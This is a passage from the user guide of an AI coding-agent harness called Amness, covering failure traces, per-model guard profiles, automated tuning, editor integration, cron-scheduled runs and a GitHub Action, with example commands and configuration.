   The option `--dir <folder>` reads traces from another folder.
2. Turn a failure into a task. In the chat, `/report case <name>` uses your last request as the task and asks you for the check:

   ```text
   /report case login-redirect
   ```

   From the shell, give everything on the command line:

   ```bash
   amness traces --case login-redirect --task "fix the redirect after login" --check "npm run test:e2e"
   ```

   The check is a command that exits with 0 only when the task is really done. The agent never sees it.
3. Run the task:

   ```bash
   amness eval --cases .amness/evals/cases --variants ab
   ```

**Example.** The report starts like this:

```text
12 session(s), 9 finished a task, 7 failure signal(s) in 3 pattern(s); 410,200 tokens, 71% of prompts served from cache

  4×  finish rejected: N failing in <path>  (3 sessions)
       for example <session> turn 6: "fix the date parsing"
```

**Limits and common problems.**

- The case holds the files committed at git `HEAD`, as text. It skips files above 150,000 characters, lock files and binary files, and stops at about 1 MB in total. Without git it uses the working tree. Uncommitted changes are not included.
- Add a `"solution"` to the case JSON to include the case in `amness eval --selftest`.
- An interruption by you is not counted as a failure.
- Status: covered by automated tests.

**Related pages.** [Tracing](#tracing), [Evaluating the harness](evaluation.md).

## Profiles: what the harness does for your model

**What it is.** A profile switches guards off for a model and changes limits. A *guard* is a check in the loop that corrects the model, for example a nudge when it stops without a reason. A guard that helps one model can be useless for the next.

**Why you would use it.** You keep the guards that help your model and drop the rest, based on a measurement.

**How to use it.**

1. Write `.amness/profile.json` (project) or `~/.amness/profile.json` (yours). The keys under `models` are name patterns, where `*` matches any text:

   ```json
   { "models": { "gpt-6*": { "off": ["nudge"], "stagnationTurns": 6, "maxSteps": 50 },
                 "claude-*": { "off": ["wrapup"] } } }
   ```

   The profile can also have a `default` entry for all models. The allowed settings are `off`, `stagnationTurns`, `maxSteps`, `contextBudget`, `review`, `toolChoice`, `thinkingBudget`, `keepThinking`, `request`, `textToolCalls`, `tier`, `tools`, `prompt`, `qualified` (written by `amness doctor`) and `note`. The guards you can switch off are `coverage toolcache nudge loop compact readdelta stuck wrapup condense schedule ledger stagnation review redact pin anchor audit argfix`.

   `"textToolCalls": true` takes tool calls that the model writes as text, when it sends no real tool call. Some local models and chat templates put a call in the answer, for example `<tool_call>{"name": "read_file", "arguments": {"path": "a.ts"}}</tool_call>`, `<function=read_file><parameter=path>a.ts</parameter></function>`, `[TOOL_CALLS] [...]`, `<|python_tag|>{...}`, or a JSON object as the whole answer. Without this setting such a call is lost, and the loop tells the model to act. A call is taken only when it names a tool the model can use and its arguments are valid; text that only talks about a tool runs nothing. Each one is counted as a `repair` event ("rescued …"). Off by default, because a model that needs it is not calling tools the normal way; `amness doctor` tells you when to turn it on. Not measured yet.

   `"tier": "local"` (or `"mid"`, `"frontier"`) says where the model sits. Without it, Amness guesses: a model on your own server (Ollama or a custom server that is not api.openai.com, api.anthropic.com or OpenRouter) is `local`; names such as `haiku`, `mini`, `luna` or `flash` are `mid`; the rest are `frontier`. The `--json` config line of `amness run` shows the tier.

   Only a tier that you set changes how Amness works with the model; a guessed tier is only shown. With `"tier": "local"` the model gets, whatever its window: a short system prompt in plain, direct steps that ends with "call finish", only the core tools in the prompt (the others are found with `tool_search`), and tool descriptions in their short form. This is what a small window already gets, now also for a weak model with a large window. Why: small models did better with fewer tools and more task-specific context (arXiv 2607.08938), and they are reliable for single tool calls but not for long plans (arXiv 2605.00334). Not measured in Amness yet: compare with `amness eval --variants full,tier:local`. Do not combine it with `/strategy plan-first`: a plan/execute phase prompt made all four small models it was tried on worse (arXiv 2605.00334); Amness warns you when you do.

   `"tools": ["read_file", "edit_file", "sh"]` offers this model only these tools (and `finish`), not even through `tool_search`. One automatic harness search cut a set of 40 tools to seven for a small model (arXiv 2607.08938).

   `"prompt": "short"` uses a system prompt from `.amness/prompts` for this model (as `/prompt short` does for the session). A prompt chosen with `/prompt` wins.

   **Each model uses its own profile.** When a job runs on another model (see [Models per job](#models-per-job-and-a-fallback)), that model's own entry applies to its calls: its window, `toolChoice`, `thinkingBudget`, `keepThinking` and `request`. A local explorer can have `"thinkingBudget": 0` while your main model thinks. A flag of `amness run` (such as `--thinking-budget`) is for the main model's calls only.

   `"toolChoice": "required"` makes the model call a tool at every step of a task run (`amness run`, and subagents everywhere; the chat's own replies ignore it, since a plain answer is fine there). The server then limits the model's output to a valid tool call. This helps local models that drift into describing what they will do, or that write broken calls. With Claude it is used only when thinking is off (Claude does not allow both). `amness run --tool-choice required` sets it for one run. Not measured yet.

   `"thinkingBudget": 4096` caps the model's thinking at 4,096 tokens per request, on a local server that supports it (llama.cpp reads it as `thinking_budget_tokens`; other servers ignore it, and it is never sent to api.openai.com). `0` turns thinking off. Use it when a slow local model thinks for minutes before each action: at 36 tokens a second, 15,000 tokens of thinking take 7 minutes, which uses up a timed run. Tested: llama.cpp stops the thinking at the budget and the model still answers. `amness run --thinking-budget 4096` sets it for one run.

   `"keepThinking": true` sends the model's earlier thinking back with the conversation, on OpenAI-compatible servers (with `chat_template_kwargs.preserve_thinking`, which Qwen's template reads). Without it, a thinking model sees only its earlier answers and tool calls, so on each step it may work out the same analysis again. Measured once on Terminal-Bench: a local Qwen spent five requests in a row re-deriving the same plan, about ten minutes, and changed nothing. The cost: the prompt grows by the kept thinking. When the prompt must shrink, old thinking is dropped first. `amness run --keep-thinking` sets it for one run. Whether it raises the pass rate is not measured yet.

   `"request": { "temperature": 0.6 }` adds fields to every model request, except that a response schema or grammar (`response_format`, `guided_json`, `grammar` and similar) is never sent together with tools to a server other than api.openai.com: in one study that stopped open-weight servers from calling tools at all, and `tool_choice: "required"` did not help (arXiv 2606.25605). Amness then sends the tools, leaves the schema out, and tells you once. For structured answers, use a request without tools (as `extract()` does). Use `request` for whatever the server accepts: sampling settings, `chat_template_kwargs` such as `{"enable_thinking": false}`, and so on. `amness run --request '{"temperature":0.6}'` adds fields for one run, over the profile's.

   `amness run` reads the profile too (earlier versions read it only in the chat app), so benchmark runs use the same per-model settings.
2. See what applies to the current model:

   ```text
   /profile
   ```

3. To choose from data, run an ablation (it removes one guard at a time) and let Amness read it. This calls your model, so it asks for confirmation:

   ```bash
   amness eval --variants ablate --trials 5 --profile-out profile.json --profile-model "gpt-6*"
   ```

   Then copy `profile.json` to `.amness/profile.json`.

The project file overrides the user file, and the lists of guards add up.

**Example.** The recommender prints a verdict for each guard, for example:

```text
guard verdicts:
  remove nudge       removing it makes no real difference to the pass rate (0 pts, ...) and lowers tokens per solved task by 1,200
  KEEP   stuck       removing it loses 17 pts (95% CI ...)
```

**Limits and common problems.**

- The recommender is careful. It recommends removal only when removing the guard is clearly better, or when it makes no difference (within 2 points) and is cheaper for each solved task. If removal clearly hurts, the guard is marked `KEEP`. Anything unclear stays on. With few tasks, the report says the evidence is weak.
- Without a profile file, every guard is on.
- The profile applies in the chat and in `amness run`. Each model reads its own entry, also when it does a job for another model.
- Status: covered by automated tests. **No profile has been measured to help on a real model yet.** The idea follows the advice to remove each part of a harness one at a time and measure the result.

**Related pages.** [Evaluating the harness](evaluation.md), [Agent loop](agent-loop.md).

## Tuning the harness (`amness tune`)

**What it is.** A command that tries to switch guards off, one at a time (and optionally other `stagnationTurns` values), on part of your tasks. It keeps a change only if it is no worse and either better or cheaper. Then it checks all kept changes together on tasks that the search never saw. If that check fails, everything is rolled back and nothing is written.

**Why you would use it.** It automates the profile search for your own tasks.

**How to use it.**

1. Show the options:

   ```bash
   amness tune --help
   ```

2. Run it on your own tasks. It prints the plan and asks before it calls the model:

   ```bash
   amness tune --cases ./my-tasks --trials 2 --stagnation 4,8
   ```

3. If a change survives both checks, Amness writes `.amness/profile.json` (or the file from `--out`). It merges the change into the model's entry and keeps everything else in the file.

**Tune several models at once.** `--models` takes a list: saved server names (from `/provider`), `provider/model`, or model ids of the current provider. Each model is tuned on its own, on the same tasks. A change goes into the profile of each model it held up for, and never into a shared default it did not earn. At the end Amness lists the changes every model kept.

```bash
amness tune --cases ./my-tasks --models 192.168.1.20:8000,openai/gpt-6-luna --tool-choice --steps 40,80
```

**What it may change.** Switching off guards (all except secret masking), the no-progress limit (`--stagnation`), the step limit (`--steps`) requiring a tool call at every step (`--tool-choice`), and per-model settings: taking tool calls written as text (`--text-tool-calls`), the local tier's prompt and tools (`--tier-local`), a system prompt (`--prompts a,b`), and a smaller tool set (`--tools read_file,grep,edit_file,sh` tries the set with each tool left out in turn). Moving a job to another model is not in reach yet: that changes your config, not a model's profile. Permissions, the sandbox, secret masking and the checks that judge the tasks are never in reach. That way it cannot win by weakening safety or the tests.

**Predictions.** Each change states what it should do: removing a guard should keep the pass rate with fewer tokens per solved task; requiring tool calls should raise the pass rate. Each step's line says whether that came true (`expected …: yes` or `no`).

**A record of every run.** Each run is saved in `.amness/tune/<time>.json`: the tasks, every step with its numbers, the predictions and the outcome, per model.

Why: self-improving harnesses (Self-Harness, arXiv 2606.09498; AHE, arXiv 2604.25850) keep a change only when it does not regress on held-out tasks, state a prediction for each edit, and keep the judges outside what is tuned. Their numbers are theirs; this command is not measured on real tasks yet.

**Example.** Each step prints a line like this:

```text
  keep  switch off nudge  pass +0 pts (CI -12 to 12), tokens per solved task -900
  drop  switch off loop   pass -8 pts (CI -20 to 3), tokens per solved task n/a
nothing survived both checks; no profile written.
```

**Limits and common problems.**

- The search space is small and fixed on purpose. It never rewrites prompts or code.
- It needs at least two tasks, so that one task can be held out.
- It costs real model calls. With few tasks, only large differences can be seen, and the output says so.
- Status: covered by automated tests with a scripted harness. **It has not been run on a real model.**

**Related pages.** [Profiles](#profiles-what-the-harness-does-for-your-model), [Evaluating the harness](evaluation.md).

## Editors: `amness acp`

**What it is.** `amness acp` speaks the [Agent Client Protocol](https://agentclientprotocol.com) on standard input and output. An editor that supports this protocol can use Amness as its coding agent.

**Why you would use it.** You use Amness inside your editor, with the editor's own permission dialogs.

**How to use it.**

1. Add Amness to the editor. In Zed, add this to the settings:

   ```json
   "agent_servers": { "Amness": { "command": "amness", "args": ["acp"] } }
   ```

2. Open the agent panel and choose Amness. It uses your configured provider and model.

Text, tool calls and plans stream to the editor. Risky actions arrive as permission requests that the editor shows. `session/cancel` stops the turn.

**Example.** The agent wants to run a shell command. The editor shows "Allow" and "Reject". If you choose "Reject", the agent is told that you rejected it in the editor.

**Limits and common problems.**

- Not implemented: loading old sessions, the editor's file and terminal methods, and a VS Code extension.
- The permission mode is fixed at `default`. Amness prints only protocol messages on stdout.
- Status: covered by automated tests with a scripted client. **Not tried inside a real editor.**

**Related pages.** [Providers](providers.md), [Safety and privacy](safety.md).

## Scheduled runs and the GitHub Action

**What it is.** Two ways to run Amness without you at the keyboard. `amness schedule` creates cron jobs. `action.yml` is a GitHub Action.

**Why you would use it.** You can run a task every night, or run it on each pull request.

**How to use it.**

1. Save a schedule. The cron expression has five fields: minute, hour, day of month, month and day of week:

   ```bash
   amness schedule add nightly "0 3 * * 1-5" "update the changelog" --verify "npm test"
   ```

2. Print the crontab lines:

   ```bash
   amness schedule install
   ```

3. When they look right, write them to your crontab. Amness adds a marked block for this project only:

   ```bash
   amness schedule install --write
   ```

4. To remove the block, run `amness schedule uninstall`. `amness schedule list` and `amness schedule remove <name>` manage the saved schedules.
5. For the GitHub Action, add a step to your workflow and give it your API key in `env`:

   ```yaml
   - uses: actions/checkout@v7
   - uses: amirsdream/Amness@main
     with:
       task: "update the changelog"
       verify: "npm test"
     env:
       OPENAI_API_KEY: ${{ secrets.OPENAI_API_KEY }}
   ```

   The inputs are `task` (required), `verify`, `provider` (default `openai`), `model`, `max-tokens` (default `300000`) and `comment` (default `true`).

**Example.** `amness schedule install` prints a line like this:

```text
0 3 * * 1-5 cd '/home/you/app' && amness run --json --verify 'npm test' 'update the changelog' >> '/home/you/app/.amness/schedule-logs/nightly.jsonl' 2>&1
```

The Action writes the result to the job summary and, on a pull request, adds a comment. The output `finished` is `true` when the agent finished and passed verify.

**Limits and common problems.**

- Scheduled runs are headless. Risky commands are denied, because there is no `--yes`. Output goes to `.amness/schedule-logs/<name>.jsonl`.
- Cron must be able to find `amness` and your API key. Set them in the crontab environment or use a wrapper script.
- The cron expression accepts numbers, ranges, lists and steps. Names such as `MON` are not accepted.
- The Action comments only on pull request events. It does not fail the job when the agent does not finish. Use the `finished` output for that.
- Status: covered by automated tests (the schedule code) and a CI check that the Action installs and reports without a key. **A run of the Action against a real model has not been tried.**

**Related pages.** [Headless and CI](headless.md), [Safety and privacy](safety.md).

## Next steps

- [Headless and CI](headless.md): run Amness without the chat.
- [Safety and privacy](safety.md): the full picture of what Amness can and cannot protect.
- [Evaluating the harness](evaluation.md): measure a feature before you rely on it.
- [Plugins](plugins.md): extend the loop with code. See also the example [house-rules plugin](../examples/plugins/house-rules.ts).
- [Roadmap](../ROADMAP.md): what is planned and what is not done.
